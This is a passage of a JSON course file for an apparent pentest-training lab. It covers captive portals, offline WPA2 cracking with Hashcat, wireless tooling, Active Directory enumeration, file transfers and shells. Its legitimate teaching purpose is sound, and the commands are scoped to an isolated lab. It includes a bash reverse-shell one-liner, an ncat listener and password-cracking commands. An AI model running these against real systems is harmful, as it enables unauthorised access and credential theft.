              ],
              "expected": "HTTP 403 before login; protected content is not returned.",
              "boundary": "Use only the local/private lab service."
            },
            {
              "command": "curl -i -c ./wifi-lab/portal-cookies.txt --data-urlencode 'lab_user=training-user' --data-urlencode 'lab_token=demo-only' http://portal.test:8080/login",
              "environment": "Kali test client → isolated portal",
              "purpose": "Submit the published synthetic marker and save the issued session cookie.",
              "options": [
                "-i includes headers",
                "-c saves cookies to the named file",
                "--data-urlencode encodes each synthetic form field",
                "The values are fixed public lab markers, not real credentials"
              ],
              "expected": "HTTP 200 and a Set-Cookie response if accepted; the event log contains status only.",
              "boundary": "Use only the synthetic values shown by the lab; never enter a real password."
            },
            {
              "command": "curl -i -b ./wifi-lab/portal-cookies.txt http://portal.test:8080/protected",
              "environment": "Kali test client → isolated portal",
              "purpose": "Use the saved cookie to access the protected synthetic resource.",
              "options": [
                "-b sends cookies from the specified jar",
                "The URL requests the protected resource"
              ],
              "expected": "HTTP 200 with synthetic protected content while the session is valid.",
              "boundary": "Do not reuse this local session cookie outside the lab."
            }
          ],
          "practice": "Show 403 before login, 200 after the synthetic login and 403 after logout/cookie removal. Explain server-side authorization.",
          "defender": "Use short-lived random session IDs, HttpOnly/SameSite cookie attributes, expiry, logout revocation, server-side checks and monitoring.",
          "quiz": {
            "question": "What proves that a captive portal enforces authorization?",
            "choices": [
              "A login page is visible",
              "A protected resource denies access before authentication and allows it only with a valid session",
              "DNS points to the gateway",
              "The SSID has a lock icon"
            ],
            "correct": 1,
            "explanation": "Authorization must be checked at the protected resource, not only at the portal page."
          },
          "workedExample": "A login page without server-side session enforcement is only an authentication UI; it is not a meaningful network access-control boundary.",
          "troubleshooting": "If a protected route returns 200 without a cookie, inspect the server handler and session lookup. If the cookie is missing, review the login response and cookie jar.",
          "cleanup": "Log out, remove the cookie jar, stop the portal and verify that unauthenticated access is denied again."
        }
      ],
      "assessment": {
        "question": "Which evidence demonstrates a portal access-control weakness?",
        "choices": [
          "The sign-in page appears",
          "An unauthenticated request reaches a protected resource and returns protected data",
          "The SSID is visible",
          "DNS responds"
        ],
        "correct": 1,
        "explanation": "A bypass requires proof of access to a protected resource without the required authorization."
      },
      "deliverable": "Captive-portal protocol map and session-bypass report using synthetic identities only."
    },
    {
      "id": "wifi-password-cracking",
      "path": "pentest",
      "title": "Wi-Fi Password Cracking and Offline Candidate Auditing",
      "level": "Medium",
      "duration": "5–8 h",
      "summary": "Convert owned WPA/WPA2 captures into offline audit formats; compare Aircrack-ng, Hashcat, hcxtools, Pyrit and Cowpatty while using synthetic passphrases.",
      "prerequisites": [
        "wifi-wpa-wpa2-attacks"
      ],
      "tools": [
        "Aircrack-ng",
        "Hashcat",
        "hcxtools",
        "Pyrit",
        "Cowpatty"
      ],
      "sections": [
        {
          "id": "wifi-capture-conversion",
          "title": "Handshake/PMKID evidence and format conversion",
          "theory": "Wi-Fi password auditing is usually an offline verification problem after a valid handshake or PMKID has been captured. The artifact must be complete, correctly associated with the target AP and in a format supported by the chosen tool. A file extension alone does not prove the capture contains usable material.",
          "deepDive": "Aircrack-ng can audit classic capture files directly. hcxtools can parse PCAP/PCAPNG and export Hashcat 22000 records. Pyrit and Cowpatty offer alternative workflows. WPA3-SAE changes offline attack feasibility; do not assume a WPA2 handshake workflow applies to SAE.",
          "workflow": "Capture only your WPA2 lab AP, preserve the original capture, hash it, inspect EAPOL frames and convert a copy with hcxtools.",
          "commands": [
            {
              "command": "sha256sum ./wifi-lab/wpa2-lab-01.cap && tshark -r ./wifi-lab/wpa2-lab-01.cap -Y eapol -T fields -e frame.number",
              "environment": "Kali native terminal · normal user · offline",
              "purpose": "Hash the capture and verify that it contains EAPOL handshake frames.",
              "options": [
                "sha256sum records file integrity",
                "&& runs the next command only if hashing succeeds",
                "tshark -r reads the saved capture",
                "-Y eapol filters EAPOL frames",
                "-T fields outputs compact fields"
              ],
              "expected": "A SHA-256 line followed by EAPOL frame numbers if the capture contains the handshake.",
              "boundary": "Use only the capture from your own lab AP; keep the original read-only."
            },
            {
              "command": "hcxpcapngtool -o ./wifi-lab/wpa-lab.22000 ./wifi-lab/wpa2-lab-01.cap",
              "environment": "Kali native terminal · normal user · offline",
              "purpose": "Convert supported handshake/PMKID material into Hashcat 22000 format.",
              "options": [
                "hcxpcapngtool parses the capture",
                "-o selects the output hash file",
                "the last argument is the input capture"
              ],
              "expected": "A conversion summary and a 22000-format output file if usable records are present; otherwise zero hashes and a reason.",
              "boundary": "Offline conversion only. Do not use captures from other networks."
            }
          ],
          "practice": "Compare the original PCAP hash, exported file hash, record count and conversion warnings. Explain why a capture with no valid handshake cannot be cracked.",
          "defender": "Reduce password-guessing risk with long random PSKs, WPA3-SAE, PMF, firmware maintenance and rogue association monitoring.",
          "quiz": {
            "question": "Why inspect EAPOL/PMKID material before password auditing?",
            "choices": [
              "To reveal plaintext passwords",
              "To establish that the capture contains usable authentication evidence",
              "To disable the AP",
              "To change the SSID"
            ],
            "correct": 1,
            "explanation": "A password audit needs valid authentication material before comparing candidates."
          },
          "workedExample": "If the conversion reports zero hashes, the output is not a candidate-audit input. Re-capture a natural test-client association and check the correct channel/BSSID.",
          "troubleshooting": "Check capture format, EAPOL frames, tool version and BSSID. A WPA3-SAE capture is not interchangeable with WPA2 PSK material.",
          "cleanup": "Keep the original PCAP and its hash; delete only generated conversion files when the lab is closed."
        },
        {
          "id": "wifi-offline-candidates",
          "title": "Hashcat, Aircrack-ng and offline candidate testing",
          "theory": "Offline candidate testing derives candidate key material locally and compares it with captured authentication data. It does not send passwords to the AP. The result depends on capture validity, SSID, candidate coverage, rules, hardware and key-derivation cost.",
          "deepDive": "Hashcat mode 22000 covers WPA-PBKDF2-PMKID+EAPOL records. Aircrack-ng can test a wordlist against WPA handshake data. Candidate generation can use dictionaries, masks and rules. A negative result only means the selected candidates did not match; it does not prove a passphrase is impossible to recover.",
          "workflow": "Create a tiny synthetic candidate list, record its hash and line count, run a short local audit, inspect status and erase temporary candidates.",
          "commands": [
            {
              "command": "wc -l ./wifi-lab/lab-candidates.txt && sha256sum ./wifi-lab/lab-candidates.txt",
              "environment": "Kali native terminal · normal user",
              "purpose": "Record the candidate count and wordlist integrity before running an audit.",
              "options": [
                "wc -l counts newline-delimited entries",
                "&& runs the hash after the count command succeeds",
                "sha256sum records the file digest"
              ],
              "expected": "A small candidate count and a SHA-256 digest.",
              "boundary": "Use synthetic lab strings only; do not add personal, leaked or organisational passwords."
            },
            {
              "command": "timeout 60s hashcat -m 22000 ./wifi-lab/wpa-lab.22000 ./wifi-lab/lab-candidates.txt --status --status-timer=5",
              "environment": "Kali native terminal · normal user · offline",
              "purpose": "Run a one-minute Hashcat test against the converted lab capture.",
              "options": [
                "timeout 60s stops the process after one minute",
                "hashcat runs the local audit",
                "-m 22000 selects WPA-PBKDF2-PMKID+EAPOL format",
                "the next argument is the captured hash file",
                "the next argument is the candidate list",
                "--status prints progress",
                "--status-timer=5 refreshes status every five seconds"
              ],
              "expected": "Hashcat reports candidate progress, speed and either a recovered synthetic key or no match before the time limit.",
              "boundary": "Use only the owned AP capture and generated synthetic wordlist. This is offline; no network guesses are sent."
            }
          ],
          "practice": "Run the same synthetic case with Aircrack-ng and Hashcat. Compare supported formats, candidate count, runtime and result. Explain why a negative result is bounded.",
          "defender": "Prefer high-entropy random PSKs, prevent WPS fallback, monitor client churn and use Enterprise EAP with validated certificates where appropriate.",
          "quiz": {
            "question": "What does a failed one-minute Hashcat run prove?",
            "choices": [
              "The key is uncrackable",
              "Only that no candidate matched within this run and candidate set",
              "The AP is WPA3",
              "The capture is necessarily invalid"
            ],
            "correct": 1,
            "explanation": "The result is limited by runtime, capture quality and candidate coverage."
          },
          "workedExample": "Hashcat speed and progress are performance measurements, not a security verdict. Report candidate count and capture quality alongside any recovery result.",
          "troubleshooting": "If mode 22000 rejects the file, re-run hcxpcapngtool and inspect its conversion output. If no candidate matches, use a known synthetic lab passphrase to confirm the capture pipeline.",
          "cleanup": "Remove synthetic candidate files and generated hash exports after keeping the approved result and hashes."
        }
      ],
      "assessment": {
        "question": "What is the correct interpretation of an offline audit with no match?",
        "choices": [
          "The password cannot be recovered by any method",
          "The tested candidates did not match the available capture",
          "The AP has no security",
          "The client is compromised"
        ],
        "correct": 1,
        "explanation": "A negative result is constrained by capture completeness and candidate coverage."
      },
      "deliverable": "Offline Wi-Fi password-audit note with capture/list hashes, conversion status, tool versions, runtime and limitations."
    },
    {
      "id": "wifi-tools-techniques",
      "path": "pentest",
      "title": "Wi-Fi Penetration-Testing Tools and Techniques",
      "level": "Medium",
      "duration": "6–10 h",
      "summary": "Select wireless tools by assessment question, understand passive/active modes, automate bounded workflows and preserve radio evidence.",
      "prerequisites": [
        "wireless-assessment",
        "wifi-wpa-wpa2-attacks"
      ],
      "tools": [
        "Aircrack-ng",
        "Kismet",
        "LinSSID",
        "WifiDB",
        "Sparrow WiFi",
        "WiGLE",
        "Air-Hammer",
        "Wacker",
        "WifiBF",
        "Wifite2",
        "Fern WiFi Cracker",
        "h4rpy",
        "Airgeddon",
        "EAPHammer",
        "Wifipumpkin3",
        "Pyrit",
        "hcxtools",
        "Bettercap",
        "Ettercap"
      ],
      "sections": [
        {
          "id": "wifi-tool-selection",
          "title": "Reconnaissance, sensors and protocol tooling",
          "theory": "A wireless toolkit covers several different tasks: interface control, passive discovery, frame capture, injection testing, offline candidate auditing, rogue-AP testing and sensor monitoring. No single tool provides a complete methodology.",
          "deepDive": "Aircrack-ng includes airmon-ng, airodump-ng, aireplay-ng, airdecap-ng and aircrack-ng. Kismet provides wireless discovery and sensor logging. LinSSID, WifiDB and Sparrow WiFi support visual reconnaissance. WiGLE is a crowdsourced wireless-location database and must be treated as OSINT, not a permission source.",
          "workflow": "Inventory available packages and versions, classify each tool as passive/active/offline, then select only the tools needed for the owned lab objective.",
          "commands": [
            {
              "command": "for t in iw nmcli airmon-ng airodump-ng aireplay-ng aircrack-ng kismet wash reaver bully tshark bettercap ettercap; do command -v \"$t\" || true; done",
              "environment": "Kali native terminal · normal user",
              "purpose": "Check which core wireless tools are installed and resolve their executable locations.",
              "options": [
                "for iterates over tool names",
                "command -v resolves an executable",
                "|| true continues when a package is missing",
                "done ends the loop"
              ],
              "expected": "Executable paths for installed tools and no path for missing tools.",
              "boundary": "This is local inventory; it does not scan or transmit on Wi-Fi."
            },
            {
              "command": "kismet --version && wifite --help | head -n 20",
              "environment": "Kali native terminal · normal user",
              "purpose": "Read local tool versions and help without starting an attack.",
              "options": [
                "--version prints the installed version",
                "&& runs the next command only if Kismet returns success",
                "--help prints Wifite usage",
                "head -n 20 limits output"
              ],
              "expected": "Version and usage output; Wifite may be absent until installed.",
              "boundary": "Help inspection only. Do not launch automated attacks on surrounding networks."
            }
          ],
          "practice": "Create a matrix with tool, task, passive/active/offline mode, required privilege, adapter support, evidence output and stop method.",
          "defender": "Blue teams can use Kismet sensors, controller inventories and WIDS alerts to track rogue APs, channel shifts and association anomalies.",
          "quiz": {
            "question": "What should determine the selection of a Wi-Fi tool?",
            "choices": [
              "The largest number of command options",
              "The question, adapter capability, scope and side effects",
              "The highest privilege available",
              "The broadest visible network list"
            ],
            "correct": 1,
            "explanation": "Tool selection should follow the objective and the agreed test boundary."
          },
          "workedExample": "Use Kismet for broad passive visibility, airodump-ng for a targeted capture, aireplay-ng for a bounded active test and Aircrack-ng/Hashcat for offline analysis.",
          "troubleshooting": "A tool may be installed but lack driver support. Confirm chipset, kernel module, monitor/AP mode and version before blaming syntax.",
          "cleanup": "Stop sensors/captures, return adapters to managed mode and store only approved evidence."
        },
        {
          "id": "wifi-automation-frameworks",
          "title": "Automated frameworks, OSINT and advanced traffic techniques",
          "theory": "Automation can combine reconnaissance, capture, password auditing and rogue-AP tasks. It is useful for repeatability but can be noisy and may select targets or actions too broadly if left at defaults.",
          "deepDive": "Study Wifite2, Fern WiFi Cracker, h4rpy and Airgeddon for automation; Air-Hammer, Wacker and WifiBF for controlled online test concepts; EAPHammer, Wifipumpkin3 and Airgeddon for rogue AP/Enterprise lab simulation; Pyrit and hcxtools for offline workflows; Bettercap and Ettercap for traffic analysis and controlled MITM demonstrations.",
          "workflow": "Review each framework's help and configuration, disable automatic target selection, bind it to your lab BSSID and adapter, set a short runtime and preserve logs.",
          "commands": [
            {
              "command": "wifite --help",
              "environment": "Kali native terminal · normal user",
              "purpose": "Inspect Wifite2 options before choosing an explicitly scoped lab workflow.",
              "options": [
                "wifite starts the framework",
                "--help prints usage without launching scans"
              ],
              "expected": "Help text for available options; version differences are possible.",
              "boundary": "Do not run without a lab BSSID, adapter, client and stop condition."
            },
            {
              "command": "eaphammer --help",
              "environment": "Kali native terminal · normal user",
              "purpose": "Inspect Enterprise Wi-Fi assessment options without launching a rogue AP.",
              "options": [
                "eaphammer is an Enterprise wireless assessment framework",
                "--help prints command usage"
              ],
              "expected": "Subcommands and option descriptions for the installed version.",
              "boundary": "Help-only step. Enterprise rogue-AP tests require a separate lab AP and synthetic identity."
            }
          ],
          "practice": "For each framework, record which sub-tools it invokes, default target behaviour, radio mode, generated files, credential-handling risks and rollback steps.",
          "defender": "Detect automation through repeated deauth frames, probe bursts, WPS attempts, unusual AP advertisements and correlated DHCP/DNS activity.",
          "quiz": {
            "question": "Why review an automated framework's defaults before running it?",
            "choices": [
              "It cannot transmit packets",
              "It may select targets or disruptive actions beyond the intended lab scope",
              "It always uses monitor mode safely",
              "It disables access-point logging"
            ],
            "correct": 1,
            "explanation": "Automation can broaden activity unless the user pins target and stops."
          },
          "workedExample": "A framework's help output and a named target filter are preparation; only a controlled run against the single lab AP is an assessment.",
          "troubleshooting": "If an automated tool reports no adapter or no AP mode, verify wireless driver support and interface state before running with elevated privileges.",
          "cleanup": "Stop the framework, verify no background processes remain, restore NetworkManager and remove temporary capture/output files."
        }
      ],
      "assessment": {
        "question": "Which principle makes automated wireless testing reproducible?",
        "choices": [
          "Accept all defaults",
          "Pin the owned AP/client/interface, record version and outputs, and define a stop condition",
          "Run every installed framework",
          "Capture all nearby traffic"
        ],
        "correct": 1,
        "explanation": "Reproducibility and scope come from target binding, configuration records and bounded execution."
      },
      "deliverable": "Wireless tooling comparison matrix and repeatable lab runbook."
    },
    {
      "id": "wifi-corporate-networks",
      "path": "pentest",
      "title": "Attacking Corporate Wi-Fi Networks",
      "level": "Advanced",
      "duration": "8–12 h",
      "summary": "Run a scoped corporate wireless assessment from radio reconnaissance and guest-network review through WPA2/WPA3/Enterprise, router exposure, internal service discovery and Active Directory attack-path validation.",
      "prerequisites": [
        "wifi-tools-techniques",
        "wifi-captive-portals",
        "active-directory-testing",
        "pivoting-tunneling"
      ],
      "tools": [
        "Kismet",
        "Aircrack-ng",
        "EAPHammer",
        "hostapd",
        "FreeRADIUS",
        "Nmap",
        "NetExec",
        "BloodHound",
        "Impacket",
        "Wireshark"
      ],
      "sections": [
        {
          "id": "corporate-wireless-engagement",
          "title": "Engagement scope, guest Wi-Fi and wireless infrastructure",
          "theory": "A corporate Wi-Fi assessment starts with the engagement letter and rules of engagement. Inventory corporate, guest, IoT and management SSIDs; identify radio/BSSID/channel/security; assess authentication, segmentation, client isolation, router/controller exposure and firmware. A guest network can be a path to internal services when VLAN/ACL boundaries are weak.",
          "deepDive": "Review WPA2-Personal, WPA3-SAE, WPA3-Enterprise, 802.1X/EAP and PMF. Study Karma/Mana behaviour: a client may probe for a remembered SSID and an access point may respond to those probe requests. Router assessment covers default management exposure, firmware level, admin interface, WPS, UPnP, management VLAN and guest-to-LAN policy. Validate each finding with a narrow request and an expected business impact.",
          "workflow": "Write a wireless scope sheet. Identify only the APs and client devices included in the lab; map the guest and internal subnets; test association, certificate policy and client isolation; then inspect router configuration and firmware.",
          "commands": [
            {
              "command": "iw dev && nmcli -f DEVICE,TYPE,STATE,CONNECTION device status && ip -br addr",
              "environment": "Kali native terminal · normal user",
              "purpose": "Inventory the wireless adapters, active connection and local interface addresses before assessment.",
              "options": [
                "iw dev lists wireless devices/interfaces",
                "&& runs each command only if the previous one succeeds",
                "nmcli -f selects device, type, state and connection",
                "ip -br addr displays interface addresses briefly"
              ],
              "expected": "Wireless interface names, active connection state and IPv4/IPv6 addresses.",
              "boundary": "Read-only inventory; redact your home SSID and public address before sharing."
            },
            {
              "command": "sudo airodump-ng --bssid <LAB_BSSID> --channel <LAB_CHANNEL> wlan1mon",
              "environment": "Kali native terminal · sudo · monitor adapter",
              "purpose": "Observe only the named corporate-lab AP and its associated test client.",
              "options": [
                "--bssid pins the capture to the lab AP",
                "--channel fixes the radio channel",
                "wlan1mon is the verified monitor interface"
              ],
              "expected": "The selected AP, advertised security and associated test-client metadata.",
              "boundary": "Use only the AP in the written assessment scope. Do not retain records from neighbouring networks."
            }
          ],
          "practice": "Create a wireless asset inventory and network diagram. Test guest client isolation against a deliberately published synthetic service, record AP firmware and identify any management interface exposed to the guest segment.",
          "defender": "Use separate SSIDs/VLANs with enforced ACLs, client isolation, controller management-plane separation, WPS disabled, PMF required where supported and secure firmware lifecycle.",
          "quiz": {
            "question": "What is the first requirement before a corporate wireless assessment?",
            "choices": [
              "Start an automated attack",
              "Written scope, owned lab targets and rules of engagement",
              "Capture all visible wireless traffic",
              "Disable the AP's logs"
            ],
            "correct": 1,
            "explanation": "A professional assessment begins by defining authorized assets, methods, timing and exclusions."
          },
          "workedExample": "A guest client can reach the lab's internal service on TCP 445. Record the source VLAN, destination, response and business impact; do not infer full domain compromise from one open port.",
          "troubleshooting": "If AP identity changes, verify the BSSID and controller inventory. If the client cannot join, inspect EAP certificate trust and RADIUS reject logs before changing security policy.",
          "cleanup": "Disconnect test clients, remove temporary profiles, restore the AP's approved security/VLAN settings and preserve the configuration diff."
        },
        {
          "id": "corporate-wifi-to-ad",
          "title": "Enterprise EAP, internal pivoting and Active Directory validation",
          "theory": "Enterprise Wi-Fi commonly uses 802.1X/EAP with a RADIUS server and a policy that assigns a VLAN/role after authentication. Once a test device obtains internal network access, a tester should determine which services are reachable, whether segmentation is effective and whether directory permissions expose attack paths.",
          "deepDive": "The second stage uses CyberQuest's separate Windows AD range, domain cyberquest.test and controller 10.77.0.10/24. It is intentionally isolated and is not automatically bridged to the physical wireless AP. Practise the same authenticated internal-network workflow in that private range: service discovery, SMB/RPC/LDAP enumeration, BloodHound collection, Kerberos/NTLM configuration review, WinRM/SMB remote management, privilege escalation, lateral movement and post-exploitation evidence. Use synthetic accounts seeded by the lab.",
          "workflow": "Complete Enterprise EAP review on the owned wireless lab. Then start the isolated Windows AD lab separately; verify the host-only route, enumerate only 10.77.0.0/24, test the seeded low-privilege account, map directory relationships and document the controlled attack path.",
          "commands": [
            {
              "command": "ip route get 10.77.0.10 && nmap -sn 10.77.0.0/24",
              "environment": "Kali native terminal · Windows AD lab network active",
              "purpose": "Verify the private route to the CyberQuest domain controller, then discover hosts only on the isolated AD subnet.",
              "options": [
                "ip route get shows the route decision for the DC IP",
                "&& stops if there is no route result",
                "nmap -sn performs host discovery without a port scan",
                "10.77.0.0/24 is the exact private AD lab network"
              ],
              "expected": "A route using the libvirt host-only interface and any responding lab hosts. The DC uses 10.77.0.10 when running.",
              "boundary": "Run only when labs/windows-ad is configured and its cyberquest-ad-isolated network is active. Never replace this CIDR with a real corporate/home subnet."
            },
            {
              "command": "nxc smb 10.77.0.10 -u <SYNTHETIC_LAB_USER> -p '<LAB_ONLY_PASSWORD>' --shares",
              "environment": "Kali native terminal · normal user · isolated AD VM",
              "purpose": "Enumerate SMB shares using the synthetic low-privilege account created by the AD lab.",
              "options": [
                "nxc smb selects NetExec's SMB module",
                "10.77.0.10 is the lab domain controller",
                "-u supplies the seeded lab account",
                "-p supplies its temporary lab password",
                "--shares requests share enumeration"
              ],
              "expected": "Authenticated/failed login status and visible share names/permissions; exact output depends on the seeded account and server settings.",
              "boundary": "Use only the synthetic account in cyberquest.test. Avoid real passwords; a shell history may retain command arguments, so use a temporary lab-only value and clear it after practice."
            }
          ],
          "practice": "In the AD lab, collect LDAP/SMB/Windows event evidence, map one misconfiguration or excessive permission, validate its impact without changing production data, then remediate and retest. Build a timeline that connects wireless association, RADIUS decision, VLAN assignment and later internal service access.",
          "defender": "Correlate RADIUS accept/reject records, AP BSSID, assigned VLAN, DHCP lease, endpoint identity, SMB/LDAP/WinRM events and Windows logons. Alert on unexpected east-west access and privileged account use.",
          "quiz": {
            "question": "Which fact proves an internal pivot was successful?",
            "choices": [
              "The client joined a guest SSID",
              "The authorized test host reached a named internal service through the documented private path",
              "A BSSID was visible",
              "The portal page loaded"
            ],
            "correct": 1,
            "explanation": "A pivot is supported by evidence that the test host reached a scoped internal destination through the expected route."
          },
          "workedExample": "The AD range is a separate host-only lab. A route to 10.77.0.10 plus an authenticated SMB response demonstrates reachability and access under the synthetic account; it does not imply the wireless lab is bridged to AD.",
          "troubleshooting": "No route: start the AD libvirt network and check virsh net-list/host routes. Authentication failure: verify the synthetic account was seeded and the VM clock/DNS are correct. Do not widen the CIDR or connect the domain to a bridged adapter.",
          "cleanup": "Exit remote sessions, remove temporary credentials and collection files, revert the disposable client/DC snapshots according to the AD lab guide, and verify cyberquest-ad-isolated remains non-forwarding."
        }
      ],
      "assessment": {
        "question": "What makes the corporate Wi-Fi assessment chain complete?",
        "choices": [
          "A successful association only",
          "Scope, radio/authentication evidence, segmentation tests, internal validation, impact, remediation and retest",
          "A deauthentication screenshot",
          "An open guest SSID"
        ],
        "correct": 1,
        "explanation": "A complete assessment connects the wireless control plane to actual internal exposure and verified remediation."
      },
      "deliverable": "Corporate wireless assessment report with engagement scope, AP inventory, EAP/RADIUS evidence, guest segmentation, internal AD path analysis and retest results."
    },
    {
      "id": "file-transfers",
      "path": "pentest",
      "title": "File Transfers and Evidence Integrity",
      "level": "Intermediate",
      "duration": "4–6 h",
      "summary": "Move controlled files between Kali and disposable Linux/Windows targets with SSH, SFTP and temporary HTTP services; verify hashes and permissions.",
      "prerequisites": [
        "assessment-setup",
        "linux-fundamentals"
      ],
      "tools": [
        "scp",
        "sftp",
        "curl",
        "Python",
        "sha256sum",
        "PowerShell"
      ],
      "sections": [
        {
          "id": "ssh-transfer",
          "title": "SSH, SCP and SFTP transfers",
          "theory": "File movement is a routine part of an assessment: collecting an approved file, transferring a harmless test payload into a target VM or moving evidence into the analyst workspace. Choose the protocol based on target support, authentication and network constraints.",
          "deepDive": "SCP copies files through SSH. SFTP provides an interactive file-transfer subsystem over SSH. SSH host-key verification protects against silently trusting a different server; do not disable it to make a transfer work. A file's name or extension does not establish its content or integrity.",
          "workflow": "Create a synthetic file, hash it, transfer it to the assigned target VM using its private address, then hash the received copy and compare results.",
          "commands": [
            {
              "command": "printf 'CyberQuest lab transfer\\n' > evidence.txt && sha256sum evidence.txt",
              "environment": "Kali host · normal user · practice directory",
              "purpose": "Create a harmless sample and record its SHA-256 digest before transfer.",
              "options": [
                "printf writes the sample text and newline",
                " > redirects output to evidence.txt and overwrites that file if it exists",
                "&& runs the hash only if file creation succeeds",
                "sha256sum calculates the digest"
              ],
              "expected": "A SHA-256 digest line ending in evidence.txt.",
              "boundary": "Use a new practice directory and synthetic content; do not overwrite real evidence."
            },
            {
              "command": "scp -P <SSH_PORT> ./evidence.txt <LAB_USER>@<TARGET_VM_IP>:/tmp/evidence.txt",
              "environment": "Kali host → named private Linux target VM",
              "purpose": "Copy the sample over the target's SSH service.",
              "options": [
                "scp is the secure-copy client",
                "-P selects the SSH port (uppercase P)",
                "./evidence.txt is the local source",
                "LAB_USER is the synthetic lab account",
                "TARGET_VM_IP is the exact private VM IP",
                "/tmp/evidence.txt is the remote destination"
              ],
              "expected": "After host-key verification and successful authentication, SCP reports the transfer size/progress and returns to the shell.",
              "boundary": "Only use the assigned private VM. Confirm the host key after rebuilding a guest; do not disable host-key checking blindly."
            }
          ],
          "practice": "Compare source and destination hashes. Record account, destination path, file mode, timestamp, authentication method and transfer outcome.",
          "defender": "Monitor unusual SSH/SFTP sessions, file creation, unexpected transfer volume and remote commands. Restrict SSH forwarding and file-transfer permissions where not needed.",
          "quiz": {
            "question": "What provides the strongest check that a file transferred intact?",
            "choices": [
              "Matching filenames",
              "Comparing source and destination cryptographic hashes",
              "Checking that SCP displayed 100%",
              "Matching file extensions"
            ],
            "correct": 1,
            "explanation": "Matching hashes support byte-for-byte integrity; filenames and progress do not."
          },
          "workedExample": "A source SHA-256 and destination SHA-256 that match show the two files contain identical bytes; keep the values in the transfer record.",
          "troubleshooting": "Permission denied: check account/path permissions. Host-key changed: verify the VM was rebuilt before updating known_hosts. Connection refused: check SSH service and private address.",
          "cleanup": "Delete only the temporary /tmp copy on the disposable target and retain the source as long as the exercise requires."
        },
        {
          "id": "http-transfer",
          "title": "Temporary HTTP transfer and evidence verification",
          "theory": "A temporary HTTP server is useful for moving a benign file between isolated hosts when SSH is not available. HTTP is not encrypted or authenticated, so bind it to a private lab address, limit the listening window and verify hashes after transfer.",
          "deepDive": "Python's http.server can provide a simple read-only download directory. It is not a production file server. Avoid serving your home directory or a directory containing private files; use a dedicated folder containing only the lab fixture.",
          "workflow": "Start a short-lived Python HTTP server on a host-only interface, download the file from the test VM, compare hashes and stop the server.",
          "commands": [
            {
              "command": "python3 -m http.server 8000 --bind 10.77.0.1 --directory ./transfer",
              "environment": "Kali host · normal user · host-only lab interface",
              "purpose": "Serve only the dedicated transfer folder on the private lab address.",
              "options": [
                "python3 starts the interpreter",
                "-m http.server runs Python's built-in HTTP server",
                "8000 selects the TCP port",
                "--bind limits the listening address to 10.77.0.1",
                "--directory selects the only directory served"
              ],
              "expected": "The server reports that it is serving the selected directory on port 8000.",
              "boundary": "Use only when 10.77.0.1 is the host-only lab interface. Do not bind to 0.0.0.0 or serve your home directory."
            },
            {
              "command": "curl -fSLO http://10.77.0.1:8000/evidence.txt && sha256sum evidence.txt",
              "environment": "Disposable Linux target VM · normal user",
              "purpose": "Download the approved sample file and hash the local copy.",
              "options": [
                "-f fails on HTTP error status",
                "-S shows errors",
                "-L follows redirects",
                "-O saves using the remote filename",
                "&& runs sha256sum only after successful download"
              ],
              "expected": "curl reports a download and sha256sum prints the local file digest.",
              "boundary": "The URL must point to your host-only lab interface. Stop the HTTP server after the transfer."
            }
          ],
          "practice": "Repeat with SFTP, then document when HTTP is unsuitable because confidentiality or authentication is required.",
          "defender": "Use HTTPS/SFTP for sensitive transfers, restrict exposed listeners, monitor web-server logs and verify file hashes.",
          "quiz": {
            "question": "Why should a temporary HTTP server bind to the host-only IP?",
            "choices": [
              "To let every device on the internet download files",
              "To limit exposure to the isolated lab network",
              "To disable TCP",
              "To encrypt HTTP"
            ],
            "correct": 1,
            "explanation": "Binding to the lab interface reduces the number of systems that can reach the temporary service."
          },
          "workedExample": "If the temporary server is bound to 10.77.0.1, only systems routed to that host-only interface can access it; compare hashes after download.",
          "troubleshooting": "Address not available: confirm the lab interface/IP. Port busy: identify the existing listener with ss -lntp. Download 404: verify the server's working directory and filename.",
          "cleanup": "Stop the server with Ctrl+C and verify port 8000 is no longer listening."
        }
      ],
      "assessment": {
        "question": "Why verify a transfer with hashes?",
        "choices": [
          "To encrypt the file",
          "To confirm the received bytes match the source",
          "To give the file a new name",
          "To grant remote access"
        ],
        "correct": 1,
        "explanation": "Hashes allow integrity comparison independent of the filename or transfer progress."
      },
      "deliverable": "Transfer record with source/destination, protocol, account, hash comparison, permissions, timestamp and cleanup status."
    },
    {
      "id": "shells-payloads",
      "path": "pentest",
      "title": "Shells, Payloads and Foothold Validation",
      "level": "Intermediate",
      "duration": "6–8 h",
      "summary": "Understand bind/reverse shells, listener direction, PTYs, payload formats, staged/stageless behaviour and controlled foothold validation on disposable targets.",
      "prerequisites": [
        "assessment-setup",
        "linux-fundamentals",
        "networking-foundations"
      ],
      "tools": [
        "Netcat",
        "Ncat",
        "Socat",
        "Metasploit",
        "msfvenom",
        "Bash",
        "Python"
      ],
      "sections": [
        {
          "id": "shell-directions",
          "title": "Bind shells, reverse shells and terminal interaction",
          "theory": "A shell is a command interpreter. A bind shell listens on the target and waits for the tester to connect. A reverse shell makes the target initiate a connection back to the tester. Network egress/ingress policy, routing and listener bind addresses determine which direction can work.",
          "deepDive": "A connection callback is not proof of administrator privileges. Validate identity, groups, process ancestry, filesystem access and the host's security boundary. A raw TCP shell may lack a proper pseudo-terminal (PTY); that affects job control, signals, line editing and interactive commands.",
          "workflow": "Use only the host-only AD lab network. Start a listener bound to the host-only Kali address, connect from a disposable target VM and run identity checks. Close the listener and confirm the port is gone.",
          "commands": [
            {
              "command": "ncat --listen --verbose --port 4444 --bind 10.77.0.1",
              "environment": "Kali host · normal user · host-only interface",
              "purpose": "Open a TCP listener bound only to the private lab address.",
              "options": [
                "ncat is Nmap's Netcat-compatible utility",
                "--listen waits for an incoming connection",
                "--verbose prints connection details",
                "--port selects TCP 4444",
                "--bind restricts listening to 10.77.0.1"
              ],
              "expected": "Ncat waits for a local-lab connection; ss -lnt shows 10.77.0.1:4444 listening.",
              "boundary": "Only bind to the host-only lab address; do not expose a listener on a public or household interface."
            },
            {
              "command": "bash -c 'bash -i >& /dev/tcp/10.77.0.1/4444 0>&1'",
              "environment": "Disposable Linux target VM · synthetic low-privilege account",
              "purpose": "Connect the test VM back to the Kali listener to demonstrate reverse-shell direction.",
              "options": [
                "bash -c runs the supplied command string",
                "bash -i starts an interactive Bash shell",
                "/dev/tcp/host/port opens a TCP connection from Bash",
                "10.77.0.1:4444 is the lab listener",
                "file descriptor redirections connect shell input/output to the socket"
              ],
              "expected": "The listener receives a connection and displays an interactive shell session; behaviour depends on Bash and terminal support.",
              "boundary": "Only run in the disposable VM with a host-only route to 10.77.0.1. Never paste this into a normal workstation or remote system."
            }
          ],
